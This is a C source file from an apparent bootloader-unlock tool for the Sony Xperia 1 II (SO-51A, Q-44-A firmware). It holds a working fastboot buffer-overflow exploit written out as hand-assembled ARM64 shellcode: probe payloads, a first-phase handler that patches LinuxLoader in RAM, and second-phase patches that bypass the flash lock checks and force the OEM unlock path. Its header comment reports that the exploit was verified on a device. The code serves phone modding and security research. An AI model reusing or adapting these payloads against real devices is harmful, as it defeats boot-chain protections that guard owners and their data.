// SPDX-License-Identifier: GPL-3.0-or-later
/*
 * target-q44a.c - X_Boot_SM8250_LA1.0_Q_44-A bootloader target specifics
 *
 * Sony Xperia 1 II docomo SO-51A (pdx203), firmware 58.0.B.8.107 (Android 10),
 * LinuxLoader PE = section1.pe extracted from
 *   bootloader_X_BOOT_SM8250_LA1_0_Q_44_A_X-FLASH-ALL-A4E9.sin
 * (PE size 745472 bytes = 0xb6000, .text 0x1000..0x99000, .data 0x99000..0xb5000).
 *
 * Derived from static analysis of the stock PE (Ghidra + capstone).
 * Every offset below was checked against the Q-44-A PE, not copied blindly
 * from q51; the q51 reference value is shown next to it where it differs.
 * The device reports the bootloader as 1320-2827_X_Boot_SM8250_LA1.0_Q_44-A
 * (mixed '-' / '_' spelling), so xperable.c registers that string plus the
 * underscore and hyphen-only variants.
 *
 *   q51 (LA1.0.1_Q_51)          Q-44-A (LA1.0_Q_44_A)
 *   stage1_cont     0x369e8     0x368e0   (bl 0x4904 at 0x368dc)
 *   test3 signature 0x36a70     0x36968   (word 0x97ffeebf = bl fastboot_fail)
 *   state struct    0xb4f50     0xb3f50   (state+0x38 = 0xb3f88, +0x40 = 0xb3f90)
 *   commit helper   0x1ecb0     0x1eba8   (w0=1, x1=0xac500, w2=0x998)
 *   state flag      0xad50d     0xac50d   (0xac500 + 0xd)
 *   "Download Finished" cache patch 0x32e98 -> 0x32d90
 *   flash check skip 0x3468c -> 0x34584  (b 0x345b4)
 *   unknown-partition branch 0x34728 -> 0x34620 (b shellcode)
 *   .text hole / shellcode 0x9907c -> 0x98eec
 *   OEM unlock patch site 0x59128 -> 0x59028 (inside OemUnlockCmd 0x58fc4)
 *
 * The only thing that cannot be derived from the PE is D = LinuxLoader - U
 * (fastboot USB buffer) and the fixed low helper addresses exercised by the
 * overflow.  q44a_ll_offset = 0x100000 was measured on SO-51A with test3
 * (distance = 0x104904 = D + 0x4904, hit from 0x0368dc).
 *
 * Verified on device (SO-51A, 2026-12-29): after a bootloader-only flash of
 * 58.0.B.8.107 (LA1.0_Q_44-A) over 58.2.B.0.520 / S_204, test3 reported the
 * expected distance, test4 patched LinuxLoader in RAM (first try) and
 * "oem unlock Y" returned OKAY; the phone came up unlocked after reboot.
 * See docs/q44a-port-static-notes.md for the full device log.
 */

#define OPW(ptr, w) \
    OPCODE(ptr, (w) & 0xff, ((w) >> 8) & 0xff, \
               ((w) >> 16) & 0xff, ((w) >> 24) & 0xff)

static const int q44a_offset = 0x80004;
static const int q44a_size   = 0x105000;
static const int q44a_unlocked_size = 0;

/* 0x97ffeebf = the `bl fastboot_fail` word (same opcode as q51) at RVA 0x36968 */
static const int64_t q44a_test3_hitadj  = -0x97ffeebfLL + 0x36968LL - 4LL;
static const int64_t q44a_test3_baseadj = -(0x97ffeebfLL + 0x36968LL);
static const int q44a_stage1_cont = 0x368e0;
static const char q44a_test4_cmd[] = "flash:fb";


/* Legacy test2 probe (p114/p118-style return-offset scan).  Kept identical to
 * the q51 block except for the shared signature; test2 was never part of the
 * verified q51 flow and is NOT validated for Q-44-A (its return-offset
 * constant 0x44dc is q51-specific).  Use test3 instead. */
static void q44a_setup_test2(unsigned char *buff, int size, int offset)
{
    int i;

    for (i = (offset % 0x80); i < size; i += 0x80) {
        OPCODE(buff + i + 0x00, 0x01, 0x00, 0x00, 0x94);        // bl     #0x04
        OPCODE(buff + i + 0x04, 0xe2, 0xff, 0xff, 0x10);        // adr    x2, #-0x04
        OPCODE(buff + i + 0x08, 0xc2, 0x03, 0x02, 0xcb);        // sub    x2, lr, x2
        OPCODE(buff + i + 0x0c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x10, 0xfd, 0xff, 0xff, 0x97);        // bl     #-0x0c
        OPW(buff + i + 0x14, 0xd2f2ffe0);                       // movz   x0, #0x97ff, lsl #16
        OPW(buff + i + 0x18, 0xf29dd7e0);                       // movk   x0, #0xeebf
        OPCODE(buff + i + 0x1c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x20, 0xf9, 0xff, 0xff, 0x97);        // bl     #-0x1c
        OPCODE(buff + i + 0x24, 0xfe, 0xff, 0xff, 0xf0);        // adrp   lr, #-0x1000
        OPCODE(buff + i + 0x28, 0xc1, 0x47, 0x40, 0xb8);        // ldr    w1, [lr], #4
        OPCODE(buff + i + 0x2c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x30, 0xf5, 0xff, 0xff, 0x97);        // bl     #-0x2c
        OPCODE(buff + i + 0x34, 0x3f, 0x00, 0x00, 0x6b);        // cmp    w1, w0
        OPCODE(buff + i + 0x38, 0x81, 0xff, 0xff, 0x54);        // b.ne   #-0x10
        OPCODE(buff + i + 0x3c, 0x06, 0x00, 0x00, 0x14);        // b      #0x18

        OPCODE(buff + i + 0x40, 0xf1, 0xff, 0xff, 0x97);        // bl     #-0x3c
        snprintf(buff + i + 0x44, 5+7, "vxyz%06x-", i);

        OPCODE(buff + i + 0x50, 0xed, 0xff, 0xff, 0x97);        // bl     #-0x4c
        OPCODE(buff + i + 0x54, 0xa0, 0xff, 0xff, 0x10);        // adr    x0, #-0x0c
        OPCODE(buff + i + 0x58, 0x61, 0xff, 0xff, 0x10);        // adr    x1, #-0x14
        OPCODE(buff + i + 0x5c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x60, 0xe9, 0xff, 0xff, 0x97);        // bl     #-0x5c
        OPCODE(buff + i + 0x64, 0x42, 0xfc, 0x44, 0xd3);        // lsr    x2, x2, #4
        OPCODE(buff + i + 0x68, 0x21, 0x00, 0x02, 0x8b);        // add    x1, x1, x2
        OPCODE(buff + i + 0x6c, 0x02, 0x00, 0x00, 0x14);        // b      #0x08

        OPCODE(buff + i + 0x70, 0xe5, 0xff, 0xff, 0x97);        // bl     #-0x6c
        OPW(buff + i + 0x74, 0xd2889b94);                       // movz   x20, #0x44dc
        OPCODE(buff + i + 0x78, 0xd4, 0x03, 0x14, 0xcb);        // sub    x20, lr, x20
        OPCODE(buff + i + 0x7c, 0x80, 0x02, 0x1f, 0xd6);        // br     x20
    }
}


/* byte-for-byte identical to q51_strlen_stub; placed every 0x1000 at page
 * offset 0x3bc, i.e. on LinuxLoader RVA 0x43bc (the low helper called by the
 * stock download-handler response path, confirmed at 0x368cc -> 0x43bc). */
static const uint32_t q44a_strlen_stub[] = {
    0xaa0003e1, 0x39400022, 0x34000062, 0x91000421,
    0x17fffffd, 0xcb000020, 0xd65f03c0,
};

static void q44a_setup_test3(unsigned char *buff, int size, int offset)
{
    int i, j;

    memset(buff, 0, size);
    if (offset < 0)
        offset = size - 0x4000;

    static const uint32_t block[] = {
        0x10000003, 0xb9406861, 0xcb010060, 0x529dd7e2,
        0x72b2ffe2, 0xb8404c61, 0x6b02003f, 0x54ffffc1,
        0xd29dd7e2, 0xf2b2ffe2, 0xf2ddd7e2, 0xf2f2ffe2,
        0xcb0303c1, 0x8b020021, 0xf8007001, 0x8b020064,
        0xf800f004,
        0xd28d2d05,     // movz   x5, #0x6968   (0x36968 = signature RVA)
        0xf2a00065,     // movk   x5, #3, lsl #16
        0xcb050064,
        0xd287f106,     // movz   x6, #0x3f88   (0xb3f88 = state+0x38)
        0xf2a00166,     // movk   x6, #0xb, lsl #16
        0x8b060085, 0xf90000a4,
        0xd61f0060,
    };

    int bs = 0x100;

    for (i = offset; i < size; i += bs) {
        snprintf(buff + (0x2000 + i / bs * 16), 8, "%06x:", i);
        for (j = 0; j < bs; j += 4)
            OPCODE(buff + i + j, 0xc0, 0x03, 0x5f, 0xd6);      // ret
        for (j = 0; j < (int)(sizeof(block) / sizeof(block[0])); j++)
            OPW(buff + i + 4 * j, block[j]);
        *(uint32_t *)(buff + i + 0x68) = i - (0x2000 + i / bs * 16);
    }

    int shift = offset & 0xfff;
    int ps = (0x3bc - shift) & 0xfff;
    for (i = offset; i < size; i += 0x1000) {
        int pos = i + ps;
        if (pos + (int)sizeof(q44a_strlen_stub) <= size)
            for (j = 0; j < (int)(sizeof(q44a_strlen_stub) / sizeof(q44a_strlen_stub[0])); j++)
                OPW(buff + pos + 4 * j, q44a_strlen_stub[j]);
    }
}


/* D = L - U.  Measured 0x100000 on SO-51A (test3 distance = 0x104904).
 * If test3 ever reports a different `distance`, set this to
 * (distance - 0x4904) and adjust q44a_size to ll_offset + 0x5000. */
static const int q44a_ll_offset = 0x100000;

/* First-phase overflow payload shared by test4/test5.
 *
 * load_pe() has placed the original LinuxLoader PE image at buff[0..].
 * Transfer byte i is written to (L - q44a_ll_offset + i), so copy the original
 * low image bytes to buff[q44a_ll_offset..q44a_ll_offset+0x4fff].  This keeps
 * all stock helpers (formatter, strlen, copy, ...) intact; only RVA 0x4904
 * (download-size parser helper, called by `bl 0x4904` at 0x368dc, return
 * 0x368e0) is patched.
 *
 * Handler:
 *  - checks (LR & 0xfff) == 0x8e0 (stage1_cont low bits), else `ret`
 *  - computes base = LR - 0x368e0
 *  - saves the original download buffer ptr and stores base into
 *    [base+0xb3f88] (state 0xb3f50 + 0x38)
 *  - stores (base + addend) and the saved buffer ptr at [x19] (U+9)
 *  - returns x0 = payloadsize to the stock handler (state+0x18, then the
 *    intact formatter/response path runs)
 */
static void q44a_setup_firstphase(unsigned char *buff, int size, int payloadsize, uint32_t addend)
{
    int i;
    unsigned char orig[0x5000];
    static const uint32_t handler_tpl[] = {
        0x53002fcb,     // ubfx   w11, w30, #0, #12
        0x52811c0c,     // mov    w12, #0x8e0   (stage1_cont & 0xfff)
        0x6b0c017f,     // cmp    w11, w12
        0x540001c1,     // b.ne   +0x38 (ret)
        0xd28d1c0b,     // movz   x11, #0x68e0
        0xf2a0006b,     // movk   x11, #3, lsl #16   -> x11 = 0x368e0
        0xcb0b03ce,     // sub    x14, x30, x11
        0xf000056d,     // adrp   x13, #0xb3000
        0x913e21ad,     // add    x13, x13, #0xf88  -> state+0x38 (0xb3f88)
        0xf94001ac,     // ldr    x12, [x13]
        0xf90001ae,     // str    x14, [x13]
        0x00000000,     // (patched with addend low half)
        0x00000000,     // (patched with addend high half)
        0x8b0f01cf,     // add    x15, x14, x15
        0xa900326f,     // stp    x15, x12, [x19]
        0x18000060,     // ldr    w0, #0x494c
        0xd65f03c0,     // ret
        0xd65f03c0,     // ret
        0x00000000,     // literal slot (patched at +0x48)
    };
    uint32_t handler[sizeof(handler_tpl) / sizeof(handler_tpl[0])];

    if (size < q44a_ll_offset)
        return;

    int copylen = (int)sizeof(orig);
    if (q44a_ll_offset + copylen > size)
        copylen = size - q44a_ll_offset;

    memcpy(orig, buff, copylen);
    memset(buff, 0, q44a_ll_offset);
    memcpy(buff + q44a_ll_offset, orig, copylen);
    if (size > q44a_ll_offset + copylen)
        memset(buff + q44a_ll_offset + copylen, 0, size - q44a_ll_offset - copylen);

    int pos = q44a_ll_offset + 0x4904;
    if (pos + (int)sizeof(handler) > size)
        return;

    memcpy(handler, handler_tpl, sizeof(handler));
    handler[11] = 0x5280000f | ((addend & 0xffff) << 5);          // mov  w15, #lo
    handler[12] = 0x72a0000f | (((addend >> 16) & 0xffff) << 5);  // movk w15, #hi, lsl 16

    for (i = 0; i < (int)(sizeof(handler) / sizeof(handler[0])); i++)
        OPW(buff + pos + 4 * i, handler[i]);
    *(uint32_t *)(buff + pos + 0x48) = payloadsize;
}

static void q44a_setup_test4(unsigned char *buff, int size, int offset, int payloadsize)
{
    (void)offset;
    q44a_setup_firstphase(buff, size, payloadsize, 0x11111111);
}

static void q44a_setup_test5(unsigned char *buff, int size, int offset, int payloadsize)
{
    (void)offset;
    q44a_setup_firstphase(buff, size, payloadsize, 0x000368e0);
}


static void q44a_patch_abl(unsigned char *ablcode, int extended)
{
    (void)extended;

    // Skip permission/lock checks in flash handler (0x34584 -> 0x345b4)
    OPW(ablcode + 0x34584, 0x1400000c);                          // b #0x30

    // Unknown partition ("No such partition.") path at 0x34620 branches to shellcode
    OPW(ablcode + 0x34620, 0x14019233);                          // b #0x648cc (0x98eec)

    // Second phase shellcode at .text hole 0x98eec (zero-filled run 0x98eec..0x99000)
    static const uint32_t sc[] = {
        0x90fffb40,     // adrp   x0, #-0x98 pages (runtime: LinuxLoader base)
        0xd2940001,     // mov    x1, #0xa000
        0xf2a00121,     // movk   x1, #9, lsl #16 (0x9a000)
        0xd50b7e20,     // dc     civac, x0
        0x91001000,     // add    x0, x0, #4
        0xeb01001f,     // cmp    x0, x1
        0x54ffffab,     // b.lt   #-0xc
        0xd508751f,     // ic     iallu
        0xd5033fdf,     // isb
        0xf840b265,     // ldur   x5, [x19, #0xb]
        0xf00000c2,     // adrp   x2, #0xb3000
        0x913e4042,     // add    x2, x2, #0xf90   -> state+0x40 (0xb3f90)
        0xf9000045,     // str    x5, [x2]
        0x90fffb43,     // adrp   x3, #-0x98 pages (runtime: LinuxLoader base)
        0xd1001a64,     // sub    x4, x19, #6
        0x9100c3e0,     // add    x0, sp, #0x30
        0x52800106,     // mov    w6, #8
        0x531c7c67,     // lsr    w7, w3, #0x1c
        0x710024ff,     // cmp    w7, #9
        0x1100c0e8,     // add    w8, w7, #0x30
        0x11015ce9,     // add    w9, w7, #0x57
        0x1a899107,     // csel   w7, w8, w9, ls
        0x39000007,     // strb   w7, [x0]
        0x91000400,     // add    x0, x0, #1
        0x531c6c63,     // lsl    w3, w3, #4
        0x710004c6,     // subs   w6, w6, #1
        0x54fffee1,     // b.ne   #-0x24
        0x528005e7,     // mov    w7, #0x2f
        0x39000007,     // strb   w7, [x0]
        0x91000400,     // add    x0, x0, #1
        0x52800106,     // mov    w6, #8
        0x531c7c87,     // lsr    w7, w4, #0x1c
        0x710024ff,     // cmp    w7, #9
        0x1100c0e8,     // add    w8, w7, #0x30
        0x11015ce9,     // add    w9, w7, #0x57
        0x1a899107,     // csel   w7, w8, w9, ls
        0x39000007,     // strb   w7, [x0]
        0x91000400,     // add    x0, x0, #1
        0x531c6c84,     // lsl    w4, w4, #4
        0x710004c6,     // subs   w6, w6, #1
        0x54fffee1,     // b.ne   #-0x24
        0x52800147,     // mov    w7, #0xa
        0x39000007,     // strb   w7, [x0]
        0x91000400,     // add    x0, x0, #1
        0x3900001f,     // strb   wzr, [x0]
        0x9100c3e0,     // add    x0, sp, #0x30
        0x17fe6d69,     // b      #0x34548 (fastboot fail path, bl 0x32464)
    };
    for (int k = 0; k < (int)(sizeof(sc) / sizeof(sc[0])); k++)
        OPW(ablcode + 0x98eec + 4 * k, sc[k]);

    // OEM unlock handler patch at 0x59028 (inside OemUnlockCmd @ 0x58fc4)
    OPW(ablcode + 0x59028 + 0x00, 0x39400662);                  // ldrb  w2, [x19, #1]
    OPW(ablcode + 0x59028 + 0x04, 0x51016042);                  // sub   w2, w2, #0x58
    OPW(ablcode + 0x59028 + 0x08, 0x7100045f);                  // cmp   w2, #1
    OPW(ablcode + 0x59028 + 0x0c, 0x54000388);                  // b.hi  #0x70 (0x590a4)
    OPW(ablcode + 0x59028 + 0x10, 0xf0000281);                  // adrp  x1, #0xac000
    OPW(ablcode + 0x59028 + 0x14, 0x91140021);                  // add   x1, x1, #0x500
    OPW(ablcode + 0x59028 + 0x18, 0x39003422);                  // strb  w2, [x1, #0xd]
    OPW(ablcode + 0x59028 + 0x1c, 0x52813302);                  // mov   w2, #0x998
    OPW(ablcode + 0x59028 + 0x20, 0x52800020);                  // mov   w0, #1
    OPW(ablcode + 0x59028 + 0x24, 0x97ff16d7);                  // bl    0x1eba8
    OPW(ablcode + 0x59028 + 0x28, 0x35fffe20);                  // cbnz  w0, #-0x3c (0x59014)
    OPW(ablcode + 0x59028 + 0x2c, 0x14000012);                  // b     #0x48 (0x5909c)

    // "Download Finished" cache clean/invalidate patch at 0x32d90
    OPW(ablcode + 0x32d90 + 0x00, 0xf9401ea0);                  // ldr   x0, [x21, #0x38]
    OPW(ablcode + 0x32d90 + 0x04, 0x8b080001);                  // add   x1, x0, x8
    OPW(ablcode + 0x32d90 + 0x08, 0xd50b7e20);                  // dc    civac, x0
    OPW(ablcode + 0x32d90 + 0x0c, 0x91001000);                  // add   x0, x0, #4
    OPW(ablcode + 0x32d90 + 0x10, 0xeb01001f);                  // cmp   x0, x1
    OPW(ablcode + 0x32d90 + 0x14, 0x54ffffab);                  // b.lt  #-0x0c
    OPW(ablcode + 0x32d90 + 0x18, 0xd5033f9f);                  // dsb   sy
    OPW(ablcode + 0x32d90 + 0x1c, 0xd508751f);                  // ic    iallu
    OPW(ablcode + 0x32d90 + 0x20, 0xd5033fdf);                  // isb
}

static const int q44a_vb_size = 0xc000;

static void q44a_test6_patch(unsigned char *vbcode, int size, int offset)
{
    (void)vbcode; (void)size; (void)offset;
}

static void q44a_test7_patch(unsigned char *ablcode, int size, int offset)
{
    (void)ablcode; (void)size; (void)offset;
}

static void q44a_test8_patch(unsigned char *ablcode, int size, int offset)
{
    (void)ablcode; (void)size; (void)offset;
}

static void q44a_test9_patch(unsigned char *vbcode, int size, int offset)
{
    (void)vbcode; (void)size; (void)offset;
}
